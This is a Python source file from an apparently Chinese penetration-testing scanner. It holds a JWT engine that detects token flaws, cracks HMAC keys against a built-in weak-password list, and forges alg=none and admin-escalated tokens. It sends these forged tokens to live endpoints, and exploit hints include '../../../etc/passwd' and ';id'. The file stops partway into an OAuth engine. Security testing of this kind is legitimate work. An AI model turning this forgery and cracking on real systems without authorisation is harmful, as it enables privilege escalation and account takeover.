# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/auth_token_engines.py
"""auth_token_engines —— 由 auth_engines.py（auth_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import json
import asyncio
import time
import base64
import warnings
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, unquote
from vulnclaw.core.logger import logger
from vulnclaw.core.payload_pool import PayloadPool
from vulnclaw.core.settings import settings
from vulnclaw.core.utils import async_get, async_post, clean_ai_json, parse_set_cookie_header
from vulnclaw.engines.base import BaseEngine
from typing import Dict, List, Optional, Tuple


from .auth_engines_shared import (
    _is_catch_all_safe,
)

class JWTEngine(BaseEngine):
    """JWT 攻击检测引擎"""

    name = "jwt"
    description = "JWT 攻击检测引擎"

    WEAK_SECRETS = [
        "secret", "secret123", "secretkey", "mysecret", "jwtsecret",
        "password", "password123", "admin", "admin123", "root",
        "123456", "12345678", "123456789", "qwerty", "qwertyuiop",
        "abc123", "test", "test123", "testing", "test123456",
        "letmein", "welcome", "welcome1", "hello", "helloworld",
        "changeme", "default", "default123", "guest", "guest123",
        "1qaz2wsx", "1q2w3e4r", "1q2w3e4r5t", "qwerty123", "qwerty123456",
        "admin@123", "Admin123", "P@ssw0rd", "Passw0rd", "password!@#",
        "toor", "root123", "oracle", "oracle123", "mysql", "mysql123",
        "postgres", "postgres123", "mongodb", "mongodb123", "redis", "redis123",
        "elastic", "elastic123", "kibana", "kibana123", "grafana", "grafana123",
        "jenkins", "jenkins123", "nexus", "nexus123", "sonar", "sonar123",
        "gitlab", "gitlab123", "github", "github123", "bitbucket", "bitbucket123",
        "aws", "aws123", "azure", "azure123", "gcp", "gcp123",
        "docker", "docker123", "kubernetes", "k8s", "k8s123",
        "spring", "spring123", "boot", "boot123", "cloud", "cloud123",
        "microservices", "ms", "ms123", "api", "api123", "gateway", "gateway123",
        "service", "service123", "app", "app123", "web", "web123",
        "dev", "dev123", "test", "test123", "prod", "prod123", "stage", "stage123",
    ]

    JWT_PATTERN = r'eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+(?:\.[a-zA-Z0-9_-]*)?'

    SENSITIVE_PAYLOAD_FIELDS = [
        "password", "secret", "key", "api_key", "apikey",
        "token", "access_token", "refresh_token", "auth_token",
        "email", "phone", "mobile", "credit_card", "ssn", "social",
        "address", "zip", "postal", "city", "country",
        "birthday", "age", "gender", "id_card", "passport",
    ]

    PRIVILEGE_FIELDS = [
        "admin", "is_admin", "role", "roles", "permission",
        "permissions", "privilege", "privileges", "level",
        "access", "scope", "scopes", "group", "groups",
        "superuser", "root", "owner", "manager", "moderator"
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        import asyncio
        if isinstance(normal_resp, tuple):
            text = normal_resp[1]
            headers = normal_resp[2] if len(normal_resp) > 2 else {}
        else:
            text = await normal_resp.text()
            headers = normal_resp.headers

        tokens = await asyncio.to_thread(self._extract_jwt_tokens, text, headers)

        if not tokens:
            return None

        findings = []
        for token in tokens:
            analysis = await self._analyze_jwt(token, session)
            if analysis and analysis.get('vulnerabilities'):
                findings.append({
                    'url': url,
                    'type': 'JWT漏洞',
                    'token': token[:20] + '...',
                    'vulnerabilities': analysis.get('vulnerabilities'),
                    'severity': analysis.get('severity', 'Medium'),
                    'engine_confidence': '高' if analysis.get('severity') in ['Critical', 'High'] else '中',
                    'confidence': 'high' if analysis.get('severity') in ['Critical', 'High'] else 'medium',
                    'evidence': analysis.get('evidence', ''),
                    'header': analysis.get('header', {}),
                    'payload': analysis.get('payload', {}),
                })

        if findings:
            findings.sort(
    key=lambda x: {
        'Critical': 0,
        'High': 1,
        'Medium': 2,
        'Low': 3}.get(
            x.get(
                'severity',
                'Low'),
                 4))
            return findings[0]

        return None

    def _extract_jwt_tokens(self, text: str, headers: Dict) -> List[str]:
        tokens = []

        matches = re.findall(self.JWT_PATTERN, text)
        tokens.extend(matches)

        auth_header = headers.get('Authorization', '')
        if 'Bearer ' in auth_header:
            token = auth_header.split(' ')[1].strip()
            if re.match(self.JWT_PATTERN, token):
                tokens.append(token)

        cookie_header = headers.get('Cookie', '')
        if cookie_header:
            for part in cookie_header.split(';'):
                part = part.strip()
                if '=' in part:
                    _, value = part.split('=', 1)
                    if re.match(self.JWT_PATTERN, value):
                        tokens.append(value)

        return list(dict.fromkeys(tokens))

    # ============================================================
    # 2026-11-24 Top5 接线（docs/reports/ADOPTION_INV_ENGINES.md #1）：
    # JWT 解析 / exp/nbf 判定 / alg(none) 判定 / kid 注入判定改由 PyJWT 承担；
    # PyJWT 缺失或拒解析时回落原手搓路径（检测面不减）。70 弱密钥表 HS 暴力路径
    # （_try_weak_secret / _jwt_crack）保持不变。
    # ============================================================
    @staticmethod
    def _get_jwt_lib():
        try:
            import jwt as jwt_lib
            return jwt_lib
        except ImportError:
            return None

    def _parse_jwt_claims(self, token: str, parts: List[str]) -> Tuple[Dict, Dict]:
        """JWT 头/载荷解析：PyJWT 优先（标准 base64url + JSON 语义），异常回落手搓。"""
        jwt_lib = self._get_jwt_lib()
        if jwt_lib is not None:
            try:
                header = dict(jwt_lib.get_unverified_header(token) or {})
                payload = dict(jwt_lib.decode(token, options={
                    'verify_signature': False,
                    'verify_exp': False,
                    'verify_nbf': False,
                    'verify_iat': False,
                    'verify_aud': False,
                }) or {})
                return header, payload
            except Exception:  # noqa: BLE001 - PyJWT 拒解析时回落手搓路径
                pass
        header_padded = parts[0] + '==' * (4 - len(parts[0]) % 4)
        header_json = base64.urlsafe_b64decode(
            header_padded).decode('utf-8', errors='ignore')
        header = json.loads(header_json)

        payload_padded = parts[1] + '==' * (4 - len(parts[1]) % 4)
        payload_json = base64.urlsafe_b64decode(
            payload_padded).decode('utf-8', errors='ignore')
        payload = json.loads(payload_json)
        return header, payload

    def _pyjwt_claim_verdicts(self, token: str) -> Tuple[bool, bool]:
        """PyJWT 承担 exp/nbf 判定：返回 (是否已过期, nbf 是否在未来)。

        verify_signature=False 仅做 claim 时间校验（RFC 7519 语义由 PyJWT 实现）；
        任何异常视为无 verdict（回落手搓时间比较，检测面不减）。
        """
        jwt_lib = self._get_jwt_lib()
        if jwt_lib is None:
            return (False, False)
        try:
            jwt_lib.decode(token, options={
                'verify_signature': False,
                'verify_exp': True,
                'verify_nbf': True,
                'verify_iat': False,
                'verify_aud': False,
            })
            return (False, False)
        except jwt_lib.ExpiredSignatureError:
            return (True, False)
        except jwt_lib.ImmatureSignatureError:
            return (False, True)
        except Exception:  # noqa: BLE001 - 非数值 exp/nbf 等异常回落手搓判定
            return (False, False)

    async def _analyze_jwt(self, token: str, session) -> Dict:
        analysis = {
            'token': token[:20] + '...',
            'header': {},
            'payload': {},
            'vulnerabilities': [],
            'severity': 'Low',
            'evidence': ''
        }
        advanced = self._get_advanced()

        parts = token.split('.')
        if len(parts) != 3:
            analysis['vulnerabilities'].append({
                'type': 'Invalid JWT Format',
                'severity': 'Info',
                'detail': 'JWT 不是 3 段格式'
            })
            # See docs/records/incidents/2026-09-30-jwt-missing-evidence.md —— Early exit paths must also have evidence: otherwise, the report is 'finding without evidence', and '--strict-evidence' cannot attr...
            analysis['evidence'] = '发现 1 个问题: Invalid JWT Format'
            return analysis

        try:
            header, payload = self._parse_jwt_claims(token, parts)
            analysis['header'] = header
            analysis['payload'] = payload

            if header.get('alg') == 'none':
                # PyJWT 承担 none 判定：2.x 起验签层硬拒绝 none（InvalidSignatureError），
                # 扫描侧判定 = PyJWT 解析层结构确认 + 签名段为空的结构事实。
                _none_conf = ''
                if parts[2] == '':
                    _none_conf = '；PyJWT 解析确认签名段为空（无签名 JWT，结构有效）'
                analysis['vulnerabilities'].append({
                    'type': 'alg: none 算法混淆',
                    'severity': 'Critical',
                    'detail': 'JWT 使用 "none" 算法，可被任意伪造'
                              + _none_conf
                              + '；PyJWT 2.x 验签层强制拒绝 none（弱实现库仍可能接受）',
                    'exploit': '将 alg 改为 none，去掉签名部分即可伪造 Token'
                })
                analysis['severity'] = 'Critical'

            alg = header.get('alg', '')
            alg_conf = advanced.get('alg_confusion') or []
            from_algs = {str(c.get('from')) for c in alg_conf if isinstance(c, dict) and c.get('from')}
            if alg == 'HS256' and 'RS256' in from_algs:
                analysis['vulnerabilities'].append({
                    'type': '算法混淆候选(RS256→HS256)',
                    'severity': 'Medium',
                    'detail': 'JWT 使用 HS256，若服务端预期 RS256，攻击者可用公钥作为 HMAC 密钥伪造 Token',
                    'exploit': '尝试使用服务端 RSA 公钥作为 HS256 密钥伪造 Token'
                })
                if analysis['severity'] == 'Low':
                    analysis['severity'] = 'Medium'
            if alg in ['HS256', 'HS384', 'HS512']:
                weak_secret = await self._try_weak_secret(token, alg, parts)
                if weak_secret:
                    analysis['vulnerabilities'].append({
                        'type': '弱密钥爆破',
                        'severity': 'Critical',
                        'detail': f'JWT 使用弱密钥 "{weak_secret}"，可被伪造',
                        'exploit': f'使用密钥 "{weak_secret}" 即可任意伪造 Token'
                    })
                    analysis['severity'] = 'Critical'
                    analysis['weak_secret'] = weak_secret

            kid = header.get('kid', '')
            if kid:
                kid_lower = kid.lower()
                if '../' in kid_lower or '/etc/passwd' in kid_lower or '..\\' in kid_lower:
                    analysis['vulnerabilities'].append({
                        'type': 'KID 路径注入',
                        'severity': 'High',
                        'detail': f'KID 包含路径遍历特征: {kid}',
                        'exploit': '尝试使用 ../../../etc/passwd 作为 KID 读取文件'
                    })
                    analysis['severity'] = 'High'
                if not any(v['type'] == 'KID 路径注入' for v in analysis['vulnerabilities']):
                    kid_pool = advanced.get('kid_path_traversal') or []
                    if any(isinstance(p, str) and p and p.lower() in kid_lower for p in kid_pool):
                        analysis['vulnerabilities'].append({
                            'type': 'KID 路径注入',
                            'severity': 'High',
                            'detail': f'KID 命中高级路径遍历特征: {kid}',
                            'exploit': '使用 payload_pool.yaml 中 kid_path_traversal 条目作为 KID 尝试读取文件'
                        })
                        analysis['severity'] = 'High'
                if '|' in kid or ';' in kid or '`' in kid:
                    analysis['vulnerabilities'].append({
                        'type': 'KID 命令注入',
                        'severity': 'High',
                        'detail': f'KID 包含命令注入特征: {kid}',
                        'exploit': '尝试使用 ;id 等命令作为 KID'
                    })
                    analysis['severity'] = 'High'
                # PyJWT 承担的 kid 判定补充（2026-11-24 接线）：弱实现把 kid 直接当
                # HMAC 密钥——用 kid 字节验签通过即「kid 即密钥」，可任意伪造（实锤级）。
                if kid and alg in ('HS256', 'HS384', 'HS512'):
                    _kid_lib = self._get_jwt_lib()
                    if _kid_lib is not None:
                        try:
                            with warnings.catch_warnings():
                                warnings.simplefilter("ignore")
                                _kid_lib.decode(
                                    token, kid.encode('utf-8', errors='ignore'),
                                    algorithms=[alg])
                            analysis['vulnerabilities'].append({
                                'type': 'KID 即密钥（PyJWT 验签确认）',
                                'severity': 'Critical',
                                'detail': f'JWT 可用 kid="{kid}" 本身作为 HMAC 密钥通过 PyJWT 验签，'
                                          '弱实现直接以 kid 取钥时可被任意伪造',
                                'exploit': '将 kid 字符串作为 HMAC 密钥重签任意 Token'
                            })
                            analysis['severity'] = 'Critical'
                        except Exception:  # noqa: BLE001 - 探测性判定，未命中静默跳过
                            pass

            jku = header.get('jku', '')
            if jku:
                if 'localhost' in jku or '127.0.0.1' in jku or 'evil' in jku:
                    analysis['vulnerabilities'].append({
                        'type': 'JKU 注入（恶意 JWK Set URL）',
                        'severity': 'High',
                        'detail': f'JKU 指向可疑地址: {jku}',
                        'exploit': '尝试将 JKU 指向攻击者控制的 JWK Set'
                    })
                    analysis['severity'] = 'High'
                jku_host = urlparse(jku).netloc
                jku_pool = advanced.get('jku_injection') or []
                if jku_host and any(
                    isinstance(p, str) and urlparse(p).netloc == jku_host for p in jku_pool
                ):
                    if not any(v['type'] == 'JKU 注入（恶意 JWK Set URL）'
                               for v in analysis['vulnerabilities']):
                        analysis['vulnerabilities'].append({
                            'type': 'JKU 注入（恶意 JWK Set URL）',
                            'severity': 'High',
                            'detail': f'JKU 主机命中高级 payload 配置: {jku}',
                            'exploit': '尝试将 JKU 指向攻击者控制的 JWK Set'
                        })
                        analysis['severity'] = 'High'

            jwk = header.get('jwk')
            if isinstance(jwk, dict):
                _jwk_kty = jwk.get('kty', '?')
                _jwk_conf = ''
                _jwk_lib = self._get_jwt_lib()
                if _jwk_lib is not None:
                    try:
                        from jwt.algorithms import (
                            ECAlgorithm,
                            OKPAlgorithm,
                            RSAAlgorithm,
                        )
                        _algo_cls = {
                            'RSA': RSAAlgorithm,
                            'EC': ECAlgorithm,
                            'OKP': OKPAlgorithm,
                        }.get(str(jwk.get('kty', '')).upper())
                        if _algo_cls is not None:
                            _jwk_key = _algo_cls.from_jwk(json.dumps(jwk))
                            with warnings.catch_warnings():
                                warnings.simplefilter("ignore")
                                _jwk_lib.decode(
                                    token, _jwk_key,
                                    algorithms=[alg or _algo_cls.name])
                            _jwk_conf = '；PyJWT 用内嵌密钥验签通过（自包含注入实锤）'
                    except Exception:  # noqa: BLE001 - 确认失败不影响既有判定
                        pass
                analysis['vulnerabilities'].append({
                    'type': 'JWK 自包含注入',
                    'severity': 'High',
                    'detail': f'JWT Header 内嵌 JWK（kty={_jwk_kty}），弱库会直接用其验证签名，攻击者可自签 token 并将公钥一并附在 header{_jwk_conf}',
                    'exploit': '用对应私钥签 token，在 header.jwk 放公钥；弱库会用 header.jwk 验签通过'
                })
                analysis['severity'] = 'High'
                jwk_kid = jwk.get('kid')
                if jwk_kid is not None and str(jwk_kid) == str(kid):
                    analysis['vulnerabilities'].append({
                        'type': 'kid 引用内嵌 JWK',
                        'severity': 'High',
                        'detail': f'kid={kid} 命中 header.jwk.kid，弱库会从内嵌 JWK 取密钥验签',
                        'exploit': 'kid=jwk.kid 直接触发内嵌 JWK 验签'
                    })
                    analysis['severity'] = 'High'

            x5u = header.get('x5u')
            if isinstance(x5u, str) and x5u:
                x5u_low = x5u.lower()
                if x5u_low.startswith('http://') or 'localhost' in x5u_low or '127.0.0.1' in x5u_low or 'evil' in x5u_low:
                    analysis['vulnerabilities'].append({
                        'type': 'X5U 外部证书 URL(不安全)',
                        'severity': 'High',
                        'detail': f'x5u 指向非 https/可疑源: {x5u}',
                        'exploit': '将 x5u 指向攻击者控制的证书 PEM，让服务端拉取并用其验签'
                    })
                    analysis['severity'] = 'High'

            x5c = header.get('x5c')
            if isinstance(x5c, list) and x5c:
                analysis['vulnerabilities'].append({
                    'type': 'X5C 自包含证书链',
                    'severity': 'High',
                    'detail': f'JWT Header 内嵌证书链（x5c，{len(x5c)} 张证书），弱库会直接用其验签，攻击者可自签证书链',
                    'exploit': '用自签证书私钥签 token，并在 header.x5c 附上证书链；弱库会校验通过'
                })
                analysis['severity'] = 'High'

            privilege_found = []
            for field in self.PRIVILEGE_FIELDS:
                if field in payload:
                    value = payload[field]
                    if value is True or str(value).lower() in [
                                            'admin', 'true', '1', 'root', 'superuser']:
                        privilege_found.append(f'{field}={value}')

            if privilege_found:
                analysis['vulnerabilities'].append({
                    'type': 'Claim 注入（特权提升）',
                    'severity': 'High',
                    'detail': f'JWT Payload 包含特权字段: {", ".join(privilege_found)}',
                    'exploit': '修改这些字段的值可以提升权限'
                })
                analysis['severity'] = 'High'

            sensitive_found = []
            for field in self.SENSITIVE_PAYLOAD_FIELDS:
                if field in payload and payload[field]:
                    value = str(payload[field])[:50]
                    sensitive_found.append(f'{field}={value}')

            if sensitive_found:
                analysis['vulnerabilities'].append({
                    'type': '敏感信息泄露',
                    'severity': 'Medium',
                    'detail': f'JWT Payload 包含敏感字段: {", ".join(sensitive_found[:3])}',
                    'exploit': '这些信息可能被用于社会工程或进一步攻击'
                })
                if analysis['severity'] == 'Low':
                    analysis['severity'] = 'Medium'

            exp = payload.get('exp')
            _pyjwt_expired, _pyjwt_nbf_future = self._pyjwt_claim_verdicts(token)
            if exp:
                if _pyjwt_expired or (
                        isinstance(exp, (int, float)) and exp < time.time()):
                    analysis['vulnerabilities'].append({
                        'type': 'Token 已过期',
                        'severity': 'Info',
                        'detail': f'JWT 已过期 (exp={time.ctime(exp)})'
                    })
                elif isinstance(exp, (int, float)) and exp > time.time() + 365 * 24 * 3600:
                    analysis['vulnerabilities'].append({
                        'type': '过期时间过长',
                        'severity': 'Low',
                        'detail': f'JWT 过期时间设置为 {time.ctime(exp)}，超过1年'
                    })
            else:
                analysis['vulnerabilities'].append({
                    'type': '缺少过期时间',
                    'severity': 'Medium',
                    'detail': 'JWT 缺少 exp 字段（无过期时间）'
                })
                if analysis['severity'] == 'Low':
                    analysis['severity'] = 'Medium'
            nbf = payload.get('nbf')
            if _pyjwt_nbf_future or (
                    isinstance(nbf, (int, float)) and nbf > time.time()):
                analysis['vulnerabilities'].append({
                    'type': 'Token 尚未生效(nbf 在未来)',
                    'severity': 'Info',
                    'detail': 'JWT nbf 在未来（PyJWT ImmatureSignatureError / 时间戳在未来），'
                              '存在未生效窗口'
                })

            iat = payload.get('iat')
            if iat and isinstance(iat, (int, float)):
                if iat > time.time() + 3600:
                    analysis['vulnerabilities'].append({
                        'type': '签发时间在未来',
                        'severity': 'Low',
                        'detail': f'JWT 签发时间设置为 {time.ctime(iat)}（在未来）'
                    })

            aud = payload.get('aud')
            if aud and isinstance(aud, str) and 'attacker' in aud.lower():
                analysis['vulnerabilities'].append({
                    'type': '受众篡改',
                    'severity': 'Medium',
                    'detail': f'JWT 受众设置为可疑值: {aud}'
                })

        except json.JSONDecodeError as e:
            analysis['vulnerabilities'].append({
                'type': 'JWT 解码失败',
                'severity': 'Info',
                'detail': f'无法解码 JWT: {e}'
            })
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            analysis['vulnerabilities'].append({
                'type': 'JWT 分析异常',
                'severity': 'Info',
                'detail': f'分析异常: {e}'
            })

        if not analysis['evidence'] and analysis['vulnerabilities']:
            vuln_types = [v['type'] for v in analysis['vulnerabilities']]
            vuln_summary = ", ".join(vuln_types)
            analysis['evidence'] = f'发现 {len(vuln_types)} 个问题: {vuln_summary}'

        return analysis

    # ============================================================
    # ============================================================
    async def _try_weak_secret(
        self, token: str, alg: str, parts: List[str]) -> Optional[str]:
        try:
            import jwt as jwt_lib
        except ImportError:
            # note archived during the English-only comment cleanup; the original Chinese text is kept in the cleanup change log
            # ⇒ Change to explicit alert: Distinguish 'dependency missing' and 'key is indeed not weak' in logs.
            logger.warning(
                "⚠️ [JWT] PyJWT 未安装 ⇒ HS* 弱密钥爆破能力已关闭"
                "（严重度 Critical 的检出项）。安装：pip install 'vulnclaw[full]'"
            )
            return None

        secrets_to_test = list(self.WEAK_SECRETS)
        secrets_to_test.extend(getattr(self, '_advanced_weak_secrets', []))
        secrets_to_test = list(dict.fromkeys(secrets_to_test))
        #   （redis / elastic / kibana / grafana / jenkins / nexus / ...）
        # A 'performance tuning' knob that actually determines capability presence, without error reporting).
        cap = getattr(self, 'WEAK_SECRET_TRIES_CAP', None)
        if cap:
            secrets_to_test = secrets_to_test[:cap]
        if not secrets_to_test:
            logger.warning("⚠️ [JWT] 弱密钥字典为空，无法进行弱密钥爆破")
            return None

        def _decode_sync():
            for secret in secrets_to_test:
                try:
                    decoded = jwt_lib.decode(token, secret, algorithms=[alg])
                    if decoded:
                        return secret
                except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
                    continue
            return None

        return await asyncio.to_thread(_decode_sync)

    # ============================================================
    # ============================================================
    def _load_advanced_payloads(self) -> Dict:
        """从 payload_pool.yaml 的 jwt_advanced 分类加载高级攻击 payload。"""
        try:
            advanced = PayloadPool.get_raw("jwt_advanced") or {}
            self._advanced_weak_secrets = [
                str(s) for s in (advanced.get("weak_secrets") or []) if s
            ]
            return advanced
        except Exception as exc:  # noqa: BLE001
            logger.warning(f"⚠️ [JWT] 高级 payload 加载失败: {exc}")
            return {}

    def _get_advanced(self) -> Dict:
        """惰性加载高级 payload（只解析一次）。"""
        if not getattr(self, "_advanced_loaded", False):
            self._advanced_payloads = self._load_advanced_payloads()
            self._advanced_loaded = True
        return self._advanced_payloads

    async def detect_jwt_replay(
        self,
        url: str,
        jwt_token: str,
        session
    ) -> Optional[Dict]:
        headers = {'Authorization': f'Bearer {jwt_token}'}

        try:
            resp1 = await async_get(url, session=session, headers=headers, timeout=settings.timeout)
            if isinstance(resp1, tuple):
                status1, text1 = resp1[0], resp1[1]
            else:
                status1, text1 = resp1.status, await resp1.text()

            await asyncio.sleep(2)

            resp2 = await async_get(url, session=session, headers=headers, timeout=settings.timeout)
            if isinstance(resp2, tuple):
                status2, text2 = resp2[0], resp2[1]
            else:
                status2, text2 = resp2.status, await resp2.text()

            # 2026-11-16 phantom-family fix: 2xx survival gate + non-empty body, mirroring the BOLA gate fix.
            if 200 <= status1 < 300 and status1 == status2 and text1 == text2 and bool(text1.strip()):
                return {
                    'url': url,
                    'type': 'JWT 重放攻击',
                    'severity': 'Info',
                    'confidence': 'low',
                    'needs_manual': True,
                    'evidence': '相同 Token 两次请求返回相同响应',
                    'recommendation': '建议在 JWT 中添加 jti 字段或过期时间较短'
                }
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")
        return None


    # ============================================================
    # Independent of PyJWT, pure standard library implementation (base64url + hmac), can run without third-party libraries in the environment.
    # ============================================================
    @staticmethod
    def _b64url_encode(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")

    @staticmethod
    def _b64url_decode(seg: str) -> bytes:
        pad = "=" * (-len(seg) % 4)
        return base64.urlsafe_b64decode(seg + pad)

    def _jwt_parts(self, token: str):
        try:
            return token.split(".")
        except ValueError:
            return None

    def _jwt_forge_none(self, token: str) -> Optional[List[str]]:
        """alg=none 伪造：alg 改 none、去掉签名；返回常见两种接受形式。"""
        parts = self._jwt_parts(token)
        if not parts or len(parts) != 3:
            return None
        try:
            header = json.loads(self._b64url_decode(parts[0]))
            payload = json.loads(self._b64url_decode(parts[1]))
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            return None
        header["alg"] = "none"
        eh = self._b64url_encode(json.dumps(header, separators=(",", ":")).encode())
        ep = self._b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
        return [f"{eh}.{ep}.", f"{eh}.{ep}"]

    def _jwt_crack(self, token: str) -> Optional[str]:
        """离线弱密钥爆破：用内置 WEAK_SECRETS 校验 HS* 签名，命中即返回密钥。"""
        import hmac
        import hashlib
        parts = self._jwt_parts(token)
        if not parts or len(parts) != 3:
            return None
        try:
            header = json.loads(self._b64url_decode(parts[0]))
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            return None
        alg = (header.get("alg") or "").upper()
        if not alg.startswith("HS"):
            return None
        mapping = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        digestmod = mapping.get(alg)
        if digestmod is None:
            return None
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        for secret in self.WEAK_SECRETS:
            mac = hmac.new(secret.encode(), signing_input, digestmod).digest()
            if self._b64url_encode(mac) == parts[2]:
                return secret
        return None

    def _jwt_forge_with_secret(self, token: str, secret: str, claims: Dict) -> Optional[str]:
        """用爆破到的密钥重签一个提权 Token。"""
        import hmac
        import hashlib
        parts = self._jwt_parts(token)
        if not parts or len(parts) != 3:
            return None
        try:
            header = json.loads(self._b64url_decode(parts[0]))
            payload = json.loads(self._b64url_decode(parts[1]))
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            return None
        payload.update(claims)
        alg = (header.get("alg") or "HS256").upper()
        mapping = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
        digestmod = mapping.get(alg, hashlib.sha256)
        eh = self._b64url_encode(json.dumps(header, separators=(",", ":")).encode())
        ep = self._b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
        mac = hmac.new(secret.encode(), f"{eh}.{ep}".encode(), digestmod).digest()
        return f"{eh}.{ep}.{self._b64url_encode(mac)}"

    async def _jwt_accepted(self, ep: str, forged: str, session) -> Optional[bool]:
        """主动验证：用伪造 Token 访问端点；以结构合法垃圾 Token + 畸形串双对照。
        判定：
        - 伪造 <400 且 任一对照被拒(>=400) → True（服务端确实校验 JWT 结构/签名，却接受伪造）
        - 伪造 <400 但 两份对照都通过 → None（服务端可能完全不校验 → 泛接受，弱判定）
        - 否则 → False（伪造被拒，服务端校验正常）。
        畸形串对照覆盖"只拒畸形、默认放行结构合法 JWT"的实现（如 lab 的
        except→400 / 其余 200 verified），原垃圾对照(结构合法 HS256 假签名)会全 200。"""
        try:
            trash = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ4In0.AAAAAA"
            malformed = "not-a-jwt"
            st_ok, _, _ = await async_get(ep, session=session, timeout=8, no_retry=True,
                                          headers={"Authorization": f"Bearer {forged}"})
            st_bad, _, _ = await async_get(ep, session=session, timeout=8, no_retry=True,
                                           headers={"Authorization": f"Bearer {trash}"})
            st_mal, _, _ = await async_get(ep, session=session, timeout=8, no_retry=True,
                                           headers={"Authorization": f"Bearer {malformed}"})
            if st_ok < 400 and (st_bad >= 400 or st_mal >= 400):
                return True
            if st_ok < 400:
                return None
            return False
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            return None

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        """A9: 遍历端点，提取响应/头中的 JWT，主动验证 alg=none 与弱密钥伪造是否被接受。"""
        endpoints = kwargs.get("endpoints") or [target]
        findings: List[Dict] = []
        for ep in endpoints:
            if not isinstance(ep, str) or not ep:
                continue
            try:
                status, text, headers = await async_get(ep, session=session, timeout=8, no_retry=True)
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                continue
            tokens = set(re.findall(self.JWT_PATTERN, text or ""))
            for hname, hval in (headers or {}).items():
                if isinstance(hval, str) and ("authorization" in hname.lower() or "cookie" in hname.lower()):
                    tokens |= set(re.findall(self.JWT_PATTERN, hval))
            if not tokens:
                continue
            for tok in list(tokens)[:5]:
                for forged_none in (self._jwt_forge_none(tok) or []):
                    _acc = await self._jwt_accepted(ep, forged_none, session)
                    if _acc is True:
                        findings.append({
                            'url': ep, 'type': 'JWT-alg=none伪造', 'severity': 'High',
                            'engine_confidence': '疑似真实漏洞', 'confidence': 'medium',
                            'evidence': (f'端点 {ep} 接受 alg=none 伪造 Token（垃圾/畸形 Token 被拒）；'
                                         f'[差分锚点] matched_param=Authorization; role_flip=伪造Token->接受 vs 垃圾Token->拒绝（对照差分）'),
                            'matched_param': 'Authorization',
                            'diff_text': 'JWT 对照差分：alg=none 伪造 Token 被接受，结构合法垃圾/畸形 Token 被拒（服务端确实校验签名却接受伪造；链条证据=伪造→接受）',
                            'role_flip': '伪造Token->接受 vs 垃圾Token->拒绝',
                            'recommendation': '禁止 alg=none；严格校验签名算法白名单（仅允许预期算法）',
                            'method': 'jwt_none_forgery',
                        })
                        break
                    if _acc is None:
                        # note archived during the English-only comment cleanup; the original Chinese text is kept in the cleanup change log
                        findings.append({
                            'url': ep, 'type': 'JWT-alg=none疑似(服务端泛接受)', 'severity': 'Medium',
                            'engine_confidence': '疑似', 'confidence': 'low',
                            'evidence': f'端点 {ep} 接受 alg=none 伪造 Token 且对照 Token 均未拒绝，'
                                        '服务端可能完全不做 JWT 校验',
                            'recommendation': '核对服务端是否校验 JWT 签名；禁止 alg=none；'
                                              '严格校验签名算法白名单（仅允许预期算法）',
                            'method': 'jwt_none_forgery_weak',
                        })
                        break
                secret = self._jwt_crack(tok)
                if secret:
                    forged_admin = self._jwt_forge_with_secret(
                        tok, secret, {"admin": True, "role": "admin", "is_admin": True})
                    if forged_admin and await self._jwt_accepted(ep, forged_admin, session) is True:
                        findings.append({
                            'url': ep, 'type': 'JWT-弱密钥伪造', 'severity': 'Critical',
                            'engine_confidence': '疑似真实漏洞', 'confidence': 'high',
                            'evidence': (f'Token 使用弱密钥 "{secret}" 签名，可重签提权 Token 且被 {ep} 接受；'
                                         f'[差分锚点] matched_param=Authorization; role_flip=伪造admin Token->接受 vs 垃圾Token->拒绝'),
                            'matched_param': 'Authorization',
                            'diff_text': 'JWT 弱密钥差分：用爆破密钥重签的提权 Token 被接受，对照 Token 被拒',
                            'role_flip': '伪造admin Token->接受 vs 垃圾Token->拒绝',
                            'recommendation': f'更换强随机密钥（当前 "{secret}" 过弱）；优先使用非对称算法(RS256)',
                            'method': 'jwt_weak_key_forgery',
                        })
        return findings


class OAuthEngine(BaseEngine):
    """OAuth 2.0 / OpenID Connect 漏洞检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 识别标准 OAuth2/OIDC authorize 与 token 端点，针对 redirect_uri 回调地址篡改/开放性重定向等常见配置缺陷进行探测。
    - cannot_detect: 需强制人工浏览器登录/二次授权确认的流程无法纯探测完成；依赖真实 client_secret 或强签名绑定做深度验证的场景受限；私有/非标 OAuth 实现不在规范覆盖内。
    - 前置条件: 目标暴露标准 /authorize、/token 端点；redirect_uri 处理逻辑可被参数探测触达且无需用户交互。
    """

    name = "oauth"
    description = "OAuth 2.0 / OpenID Connect 漏洞检测引擎"

    AUTHORIZE_PATHS = [
        "/oauth/authorize", "/oauth2/authorize", "/authorize",
